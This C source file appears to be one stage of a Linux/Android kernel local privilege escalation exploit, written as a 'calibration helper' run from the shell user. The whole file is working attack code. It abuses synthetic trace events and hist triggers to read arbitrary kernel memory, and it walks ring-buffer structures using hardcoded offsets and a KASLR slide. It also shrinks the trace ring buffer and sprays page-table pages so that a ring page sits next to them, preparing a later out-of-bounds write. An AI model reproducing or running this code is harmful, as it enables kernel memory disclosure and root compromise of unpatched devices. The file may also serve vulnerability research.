// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 UNNUM-769c88155844 research contributors
/* calib769c.c - Stage 3 calibration helper for the 769c synth-stack LPE.
 *
 * Shell (uid 2000) tool. Uses the 99163 string-read primitive (synth char[]
 * + rss_stat hist action + trace_pipe_raw) to walk kernel structures:
 *   global_trace -> array_buffer.buffer -> trace_buffer.buffers[cpu]
 *   -> ring_buffer_per_cpu.pages -> buffer_page.page (direct map address)
 *   -> next buffer_page -> its page
 * and reads the first bytes of each ring page's physical neighbour
 * (page + 4096) to see whether it is one of our PTE pages (first qword ==
 * PTE_zero 0x01600000ca142fc3 after the spray).
 *
 * Modes:
 *   calib769c walk [slide]            read-only structure walk (no shrink)
 *   calib769c check [slide] [regions] shrink ring to 2 pages/CPU, spray
 *                                     PTE pages (default 30000 regions),
 *                                     then walk + neighbour check
 *
 * Safety: "walk" changes no ring buffer size and writes no OOB.  "check"
 * shrinks the ring buffer and sprays PTE pages (both user-space effects) but
 * still performs NO cross-page OOB write.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define TR          "/sys/kernel/tracing"
#define TRIG        TR "/events/kmem/rss_stat/trigger"
#define SYNTH       TR "/synthetic_events"
#define TRACE       TR "/trace"
#define TRACING_ON  TR "/tracing_on"

#define PTE_ZERO    0x01600000ca142fc3ULL

static int g_fail = 0;
static int g_cpu = 6;      /* target ring (CPU6) */
static int g_read_cpu = 5; /* CPU used for the 99163 read events */
static int g_pid = 0;
static char g_hist[320];
static int g_hist_added = 0;
static int g_synth_created = 0;
static int g_enable_added = 0;
static int g_marker_fd = -1;
static uint8_t *g_pool = NULL;
static size_t g_pool_off = 0, g_pool_sz = 0;
static int g_orig_buf_kb = -1;

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    fputs("CALIB769C: ", stdout);
    vfprintf(stdout, fmt, ap);
    fputc('\n', stdout);
    fflush(stdout);
    va_end(ap);
}
static void check(int cond, const char *name) {
    if (cond) logmsg("CHECK PASS %s", name);
    else { logmsg("CHECK FAIL %s", name); g_fail++; }
}
static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) { logmsg("open_append %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_append %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) { logmsg("open_plain %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_plain %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int reset_trace(void) {
    int fd = open(TRACE, O_WRONLY | O_TRUNC);
    if (fd < 0) return -1;
    close(fd);
    return 0;
}
static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sz - 1);
    int e = errno; close(fd);
    if (n < 0) { errno = e; return -1; }
    buf[n] = 0;
    return (int)n;
}
static int pool_init(void) {
    g_pool_sz = 16 << 20;
    g_pool = mmap(NULL, g_pool_sz, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_pool == MAP_FAILED) { g_pool = NULL; return -1; }
    g_pool_off = 0;
    return 0;
}
static int fault_page(void) {
    if (!g_pool || g_pool_off + 4096 > g_pool_sz) return -1;
    volatile uint8_t *p = g_pool + g_pool_off;
    g_pool_off += 4096;
    *p = 0x5a;
    return 0;
}
static int pin_cpu(int cpu) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}
static void touch_stack(int depth) {
    volatile char buf[4096];
    buf[0] = (char)depth;
    buf[4095] = (char)depth;
    if (depth > 0) touch_stack(depth - 1);
}

/* Parse a raw ring page: find a synth cc_s event (char[] dynamic field).
 * Layout: entry(8) + fields[0](offset u16@8, len u16@10) + string at offset 16.
 * Returns length of the string (excluding NUL), bytes copied to out. */
static int parse_cc_s(const uint8_t *raw, size_t len, uint8_t *out, int outsz) {
    size_t off = 16; /* buffer_data_page header */
    while (off + 4 <= len) {
        uint32_t hdr;
        memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f, td = hdr >> 5;
        size_t evlen = 0, doff = 0;
        if (tl == 0) {
            if (off + 8 > len) break;
            uint32_t dl; memcpy(&dl, raw + off + 4, 4);
            evlen = (size_t)dl + 4; doff = 8;
            if (evlen < 8 || evlen > len - off) break;
        } else if (tl <= 28) {
            evlen = (size_t)tl * 4 + 4; doff = 4;
            if (evlen > len - off) break;
        } else if (tl == 29) {
            if (td == 0) break;
            if (off + 8 > len) break;
            uint32_t dl; memcpy(&dl, raw + off + 4, 4);
            evlen = (size_t)dl + 4;
            if (evlen < 8 || evlen > len - off) break;
            off += evlen; continue;
        } else if (tl == 30) { if (off + 4 > len) break; off += 4; continue; }
        else if (tl == 31) { if (off + 8 > len) break; off += 8; continue; }
        else break;
        const uint8_t *p = raw + off + doff;
        size_t plen = evlen - doff;
        if (plen >= 17) {
            uint16_t d_off, d_len;
            memcpy(&d_off, p + 8, 2);
            memcpy(&d_len, p + 10, 2);
            /* synth cc_s event: dynamic field at offset 16; d_len counts the
             * trailing NUL (d_len = strlen + 1); payload = ALIGN(16+d_len,4) */
            if (d_off == 16 && d_len >= 1 && d_len <= 4096 &&
                plen >= (size_t)16 + d_len &&
                p[16 + d_len - 1] == 0 &&
                plen == (((size_t)16 + d_len + 3) & ~(size_t)3)) {
                int n = (int)d_len - 1; /* string length without NUL */
                if (n > outsz - 1) n = outsz - 1;
                memcpy(out, p + 16, (size_t)n);
                out[n] = 0;
                return n;
            }
        }
        off += evlen;
    }
    return -1;
}

/* 99163-style string read of kernel address addr (Shell, Enforcing).
 * Returns length of string bytes copied (excluding NUL), or -1. */
static int synth_read(uint64_t addr, uint8_t *out, int outsz) {
    char rawp[128];
    snprintf(rawp, sizeof(rawp), TR "/per_cpu/cpu%d/trace_pipe_raw", g_read_cpu);
    if (g_hist_added) {
        char s[400];
        snprintf(s, sizeof(s), "!%s", g_hist);
        write_append(TRIG, s);
        g_hist_added = 0;
    }
    snprintf(g_hist, sizeof(g_hist),
             "hist:keys=common_pid:ptr=0x%llx:onmatch(kmem.rss_stat).cc_s($ptr)",
             (unsigned long long)addr);
    if (write_append(TRIG, g_hist) != 0)
        return -1;
    g_hist_added = 1;
    if (reset_trace() != 0)
        return -1;
    write_plain(TR "/events/kmem/rss_stat/enable", "1");
    if (write_plain(TRACING_ON, "1") != 0)
        return -1;
    if (fault_page() != 0) {
        write_plain(TRACING_ON, "0");
        write_plain(TR "/events/kmem/rss_stat/enable", "0");
        return -1;
    }
    write_plain(TRACING_ON, "0");
    write_plain(TR "/events/kmem/rss_stat/enable", "0");
    int rfd = open(rawp, O_RDONLY | O_NONBLOCK);
    if (rfd < 0) { logmsg("synth_read: open raw failed: %s", strerror(errno)); return -1; }
    uint8_t raw[4096];
    ssize_t n = read(rfd, raw, sizeof(raw));
    int e = errno;
    close(rfd);
    if (n < 16) { logmsg("synth_read(0x%llx): raw read n=%zd e=%d", (unsigned long long)addr, n, e); return -1; }
    int pr = parse_cc_s(raw, (size_t)n, out, outsz);
    if (pr < 0) {
        char hx[200]; int o = 0;
        for (int i = 0; i < 48 && i < n; i++) o += snprintf(hx + o, sizeof(hx) - o, "%02x", raw[i]);
        hx[o] = 0;
        logmsg("synth_read(0x%llx): parse failed n=%zd commit=%u head=%s", (unsigned long long)addr, n, (unsigned)*(uint32_t*)(raw+8), hx);
    }
    return pr;
}

/* Read 8 bytes at kernel address addr. */
static int read_u64(uint64_t addr, uint64_t *out) {
    uint8_t b[8] = {0};
    int pos = 0, calls = 0;
    while (pos < 8 && calls < 10) {
        uint8_t s[300];
        int n = synth_read(addr + (uint64_t)pos, s, sizeof(s));
        calls++;
        if (n < 0)
            return -1;
        int rem = 8 - pos;
        int take = n < rem ? n : rem;
        if (take > 0)
            memcpy(b + pos, s, (size_t)take);
        pos += take;
        if (pos < 8) { b[pos] = 0; pos++; } /* NUL terminator byte */
    }
    if (pos < 8)
        return -1;
    memcpy(out, b, 8);
    return 0;
}

/* Read up to max bytes of string at addr (for validation prints). */
static int read_str(uint64_t addr, char *out, int outsz) {
    uint8_t s[300];
    int n = synth_read(addr, s, sizeof(s));
    if (n < 0) return -1;
    if (n > outsz - 1) n = outsz - 1;
    memcpy(out, s, (size_t)n);
    out[n] = 0;
    return n;
}

static void cleanup(void) {
    logmsg("cleanup: start");
    write_plain(TRACING_ON, "0");
    if (g_hist_added) {
        char s[400];
        snprintf(s, sizeof(s), "!%s", g_hist);
        write_append(TRIG, s);
        g_hist_added = 0;
    }
    if (g_enable_added) {
        write_append(TRIG, "!enable_event:synthetic:cc_s");
        g_enable_added = 0;
        write_append(TRIG, "disable_event:synthetic:cc_s");
        fault_page();
        write_append(TRIG, "!disable_event:synthetic:cc_s");
    }
    if (g_synth_created) {
        write_append(SYNTH, "!cc_s");
        g_synth_created = 0;
    }
    if (g_orig_buf_kb > 0) {
        char b[32];
        snprintf(b, sizeof(b), "%d", g_orig_buf_kb);
        write_plain(TR "/buffer_size_kb", b);
    }
    reset_trace();
    logmsg("cleanup: done");
}

static int precheck(void) {
    char buf[4096];
    int ok = 1;
    if (read_file(TRACING_ON, buf, sizeof(buf)) < 0 || atoi(buf) != 0) {
        logmsg("PRECHECK tracing_on != 0"); ok = 0;
    }
    if (read_file(SYNTH, buf, sizeof(buf)) < 0 || buf[0] != '\0') {
        logmsg("PRECHECK synthetic_events not empty: [%s]", buf); ok = 0;
    }
    if (read_file(TRIG, buf, sizeof(buf)) < 0 ||
        strstr(buf, "hist:") || strstr(buf, "enable_event:") || strstr(buf, "disable_event:")) {
        logmsg("PRECHECK rss_stat trigger active: [%s]", buf); ok = 0;
    }
    if (read_file(TR "/buffer_size_kb", buf, sizeof(buf)) < 0) {
        logmsg("PRECHECK cannot read buffer_size_kb"); ok = 0;
    } else {
        g_orig_buf_kb = atoi(buf);
    }
    if (!ok) return -1;
    logmsg("PRECHECK ok buffer_size_kb=%d", g_orig_buf_kb);
    return 0;
}

/* Allocate `regions` 2MB-aligned regions and read-fault page 0 of each so
 * the kernel allocates one L3 PTE page per region (zero-page mapping, no
 * anonymous data page). Returns the mapping base or NULL. */
static uint8_t *spray_pte_pages(int regions, const char *tag) {
    size_t len = (size_t)regions * (2u << 20) + (2u << 20);
    uint8_t *raw = mmap(NULL, len, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (raw == MAP_FAILED) { logmsg("spray mmap failed: %s", strerror(errno)); return NULL; }
    uintptr_t base = ((uintptr_t)raw + (2u << 20) - 1) & ~(uintptr_t)((2u << 20) - 1);
    for (int i = 0; i < regions; i++) {
        volatile uint8_t *p = (volatile uint8_t *)(base + (uintptr_t)i * (2u << 20));
        (void)*p;
    }
    logmsg("spray[%s] done: regions=%d base=0x%llx", tag, regions, (unsigned long long)base);
    return (uint8_t *)base;
}

int main(int argc, char **argv) {
    int mode_check = 0, mode_grow = 0, mode_all = 0;
    uint64_t slide = 0x24bf000000ULL;
    int regions = 30000, regions_b = 0;
    if (argc > 1 && strcmp(argv[1], "check") == 0) mode_check = 1;
    if (argc > 1 && strcmp(argv[1], "grow") == 0) mode_grow = 1;
    if (argc > 1 && strcmp(argv[1], "growall") == 0) { mode_grow = 1; mode_all = 1; }
    if (argc > 2) slide = strtoull(argv[2], NULL, 0);
    if (mode_grow) {
        if (argc > 3) regions = atoi(argv[3]);
        if (argc > 4) regions_b = atoi(argv[4]);
        if (argc > 5) g_read_cpu = atoi(argv[5]);
    } else {
        if (argc > 3) regions = atoi(argv[3]);
        if (argc > 4) g_read_cpu = atoi(argv[4]);
    }
    g_pid = (int)syscall(SYS_gettid);
    logmsg("start tid=%d uid=%d mode=%s slide=0x%llx regionsA=%d regionsB=%d target_cpu=%d read_cpu=%d",
           g_pid, (int)getuid(), mode_check ? "check" : (mode_grow ? (mode_all ? "growall" : "grow") : "walk"),
           (unsigned long long)slide, regions, regions_b, g_cpu, g_read_cpu);
    if (precheck() != 0) { logmsg("ABORT precheck"); return 2; }
    if (pin_cpu(g_cpu) != 0) { logmsg("ABORT pin"); return 2; }
    if (pool_init() != 0) { logmsg("ABORT pool"); return 2; }
    touch_stack(16);

    /* synth cc_s + enable_event + warm-up */
    if (write_append(SYNTH, "cc_s char[] s") != 0) { logmsg("ABORT synth"); return 3; }
    g_synth_created = 1;
    if (write_append(TRIG, "enable_event:synthetic:cc_s") != 0) { logmsg("ABORT enable_event"); cleanup(); return 3; }
    g_enable_added = 1;
    fault_page(); /* warm-up: clears SOFT_DISABLED on cc_s */
    logmsg("synth cc_s ready");

    if (mode_check || mode_grow) {
        char b[32];
        snprintf(b, sizeof(b), "%d", 7);
        if (write_plain(TR "/buffer_size_kb", b) != 0) {
            logmsg("ABORT shrink failed");
            cleanup();
            return 5;
        }
        char cur[64];
        read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("shrink: buffer_size_kb=%s (expect 7)", cur);
        check(atoi(cur) == 7, "shrink_to_2_pages");
        if (regions > 0) {
            if (mode_all) {
                for (int c = 0; c < 8; c++) {
                    pin_cpu(c);
                    if (spray_pte_pages(regions, "A") == NULL) { logmsg("ABORT spray A cpu%d failed", c); cleanup(); return 5; }
                }
                pin_cpu(g_cpu);
            } else if (spray_pte_pages(regions, "A") == NULL) {
                logmsg("ABORT spray A failed");
                cleanup();
                return 5;
            }
        }
        if (mode_grow) {
            pin_cpu(g_cpu);
            snprintf(b, sizeof(b), "%d", 11);
            if (write_plain(TR "/buffer_size_kb", b) != 0) {
                logmsg("ABORT grow failed");
                cleanup();
                return 5;
            }
            read_file(TR "/buffer_size_kb", cur, sizeof(cur));
            logmsg("grow: buffer_size_kb=%s (expect 11 -> 3 pages)", cur);
            check(atoi(cur) == 11, "grow_to_3_pages");
            if (regions_b > 0) {
                if (mode_all) {
                    /* spray B immediately on CPU6 (right after the grow) */
                    pin_cpu(g_cpu);
                    if (spray_pte_pages(regions_b, "B6") == NULL) { logmsg("ABORT spray B cpu6 failed"); cleanup(); return 5; }
                } else if (spray_pte_pages(regions_b, "B") == NULL) {
                    logmsg("ABORT spray B failed");
                    cleanup();
                    return 5;
                }
            }
        }
        {
            char mb[4096];
            read_file("/proc/meminfo", mb, sizeof(mb));
            char *a = strstr(mb, "MemFree:");
            char *b2 = strstr(mb, "PageTables:");
            if (a) { char *e = strchr(a, '\n'); if (e) *e = 0; logmsg("meminfo %s", a); }
            if (b2) { char *e = strchr(b2, '\n'); if (e) *e = 0; logmsg("meminfo %s", b2); }
            if (read_file("/proc/buddyinfo", mb, sizeof(mb)) > 0) {
                char *e = strchr(mb, '\n'); if (e) *e = 0;
                logmsg("buddyinfo after spray: %s", mb);
            }
        }
    }

    if (argc > 1 && strcmp(argv[1], "read") == 0) {
        uint64_t a = strtoull(argv[2], NULL, 0);
        uint64_t v = 0;
        int rr = read_u64(a, &v);
        logmsg("read_u64(0x%llx) = %d -> 0x%llx", (unsigned long long)a, rr, (unsigned long long)v);
        cleanup();
        return 0;
    }

    /* ---- structure walk of the target CPU ring (reads on g_read_cpu) ---- */
    pin_cpu(g_read_cpu);
    uint64_t global_trace_rt = 0xffffffc0827a4f38ULL + slide;
    uint64_t p = 0;
    int r;

    r = read_u64(global_trace_rt + 0x20, &p);
    logmsg("global_trace+0x20 (array_buffer.buffer) read=%d -> 0x%llx", r, (unsigned long long)p);
    if (r != 0 || (p >> 48) != 0xffff) { logmsg("ABORT trace_buffer read"); cleanup(); return 4; }
    uint64_t tr_buf = p;

    r = read_u64(tr_buf + 0x48, &p);
    logmsg("trace_buffer+0x48 (buffers) read=%d -> 0x%llx", r, (unsigned long long)p);
    if (r != 0) { logmsg("ABORT buffers read"); cleanup(); return 4; }
    uint64_t buffers = p;

    r = read_u64(buffers + (uint64_t)g_cpu * 8, &p);
    logmsg("buffers[%d] read=%d -> 0x%llx", g_cpu, r, (unsigned long long)p);
    if (r != 0 || (p >> 48) != 0xffff) { logmsg("ABORT cpu_buffer read"); cleanup(); return 4; }
    uint64_t cpu_buf = p;

    uint64_t nr_pages = 0;
    r = read_u64(cpu_buf + 0x28, &nr_pages);
    logmsg("cpu_buffer.nr_pages read=%d -> %llu", r, (unsigned long long)nr_pages);

    uint64_t head_pg = 0, tail_pg = 0, commit_pg = 0, reader_pg = 0;
    read_u64(cpu_buf + 0x48, &head_pg);
    read_u64(cpu_buf + 0x50, &tail_pg);
    read_u64(cpu_buf + 0x58, &commit_pg);
    read_u64(cpu_buf + 0x60, &reader_pg);
    logmsg("cpu_buffer head=0x%llx tail=0x%llx commit=0x%llx reader=0x%llx",
           (unsigned long long)head_pg, (unsigned long long)tail_pg,
           (unsigned long long)commit_pg, (unsigned long long)reader_pg);

    r = read_u64(cpu_buf + 0x38, &p);
    logmsg("cpu_buffer.pages read=%d -> 0x%llx", r, (unsigned long long)p);
    if (r != 0 || (p >> 48) != 0xffff) { logmsg("ABORT pages read"); cleanup(); return 4; }
    uint64_t bpage_p = p;   /* reset sets tail_page = list_entry(pages) = this bpage */

    /* inspect buffer_page structs: P=pages, Q=P->list.next, N1=Q->list.next (grow), R=reader_page */
    uint64_t bps[4] = { bpage_p, 0, 0, reader_pg };
    const char *bpname[4] = { "P", "Q", "N1", "R" };
    uint64_t nxt = 0;
    read_u64(bpage_p + 0x00, &nxt);
    uint64_t q = nxt & ~3ULL;
    logmsg("bpage(P)+0x00 list.next raw=0x%llx masked=0x%llx", (unsigned long long)nxt, (unsigned long long)q);
    bps[1] = q;
    if (q && (q >> 48) == 0xffff) {
        uint64_t nxt2 = 0;
        read_u64(q + 0x00, &nxt2);
        uint64_t n1 = nxt2 & ~3ULL;
        logmsg("bpage(Q)+0x00 list.next raw=0x%llx masked=0x%llx", (unsigned long long)nxt2, (unsigned long long)n1);
        bps[2] = n1;
    }
    int nbps = mode_grow ? 4 : 3;

    for (int i = 0; i < nbps; i++) {
        uint64_t bp = bps[i];
        if (!bp || (bp >> 48) != 0xffff) continue;
        uint64_t pg = 0, wr = 0;
        read_u64(bp + 0x38, &pg);
        read_u64(bp + 0x10, &wr);
        int in_dm = (pg >= 0xffffff8000000000ULL && pg < 0xffffffc000000000ULL);
        logmsg("bp[%s]=0x%llx page=0x%llx pfn=0x%llx in_dm=%d write=0x%llx",
               bpname[i], (unsigned long long)bp, (unsigned long long)pg,
               (unsigned long long)((pg - 0xffffff8000000000ULL) >> 12), in_dm,
               (unsigned long long)(wr & 0xfffff));
        if (!in_dm) continue;
        uint64_t nb = pg + 4096;
        uint64_t qw[8] = {0};
        int qerr = 0;
        for (int k = 0; k < 8; k++) {
            if (read_u64(nb + (uint64_t)k * 8, &qw[k]) != 0) { qerr++; qw[k] = 0xdeadbeefdeadbeefULL; }
        }
        if (qerr) logmsg("bp[%s] neighbour read errors=%d", bpname[i], qerr);
        logmsg("bp[%s] neighbour pfn=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx q6=0x%llx q7=0x%llx",
               bpname[i], (unsigned long long)((nb - 0xffffff8000000000ULL) >> 12),
               (unsigned long long)qw[0], (unsigned long long)qw[1], (unsigned long long)qw[2],
               (unsigned long long)qw[3], (unsigned long long)qw[4], (unsigned long long)qw[5],
               (unsigned long long)qw[6], (unsigned long long)qw[7]);
        if (i < 3) {
            int is_pte_zero = (qw[0] == PTE_ZERO && qw[1] == 0 && qw[2] == 0 && qw[3] == 0);
            logmsg("bp[%s] neighbour_is_our_pte_zero=%d (expect q0=0x%llx)",
                   bpname[i], is_pte_zero, (unsigned long long)PTE_ZERO);
            if (mode_check || (mode_grow && i == 2) || (mode_all && i < 3)) {
                char nm[40]; snprintf(nm, sizeof(nm), "neighbour_%s_is_our_pte_zero", bpname[i]);
                check(is_pte_zero, nm);
            }
        }
    }

    /* re-read pages to confirm stability */
    {
        uint64_t p2 = 0;
        read_u64(cpu_buf + 0x38, &p2);
        logmsg("stability: cpu_buffer.pages re-read=0x%llx (was 0x%llx) %s",
               (unsigned long long)p2, (unsigned long long)bpage_p,
               p2 == bpage_p ? "STABLE" : "CHANGED");
    }
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "pause") == 0) {
            logmsg("pausing 25s for external kpageflags inspection");
            sleep(25);
        }
    }

    cleanup();
    logmsg("RESULT fail_count=%d", g_fail);
    return g_fail ? 1 : 0;
}
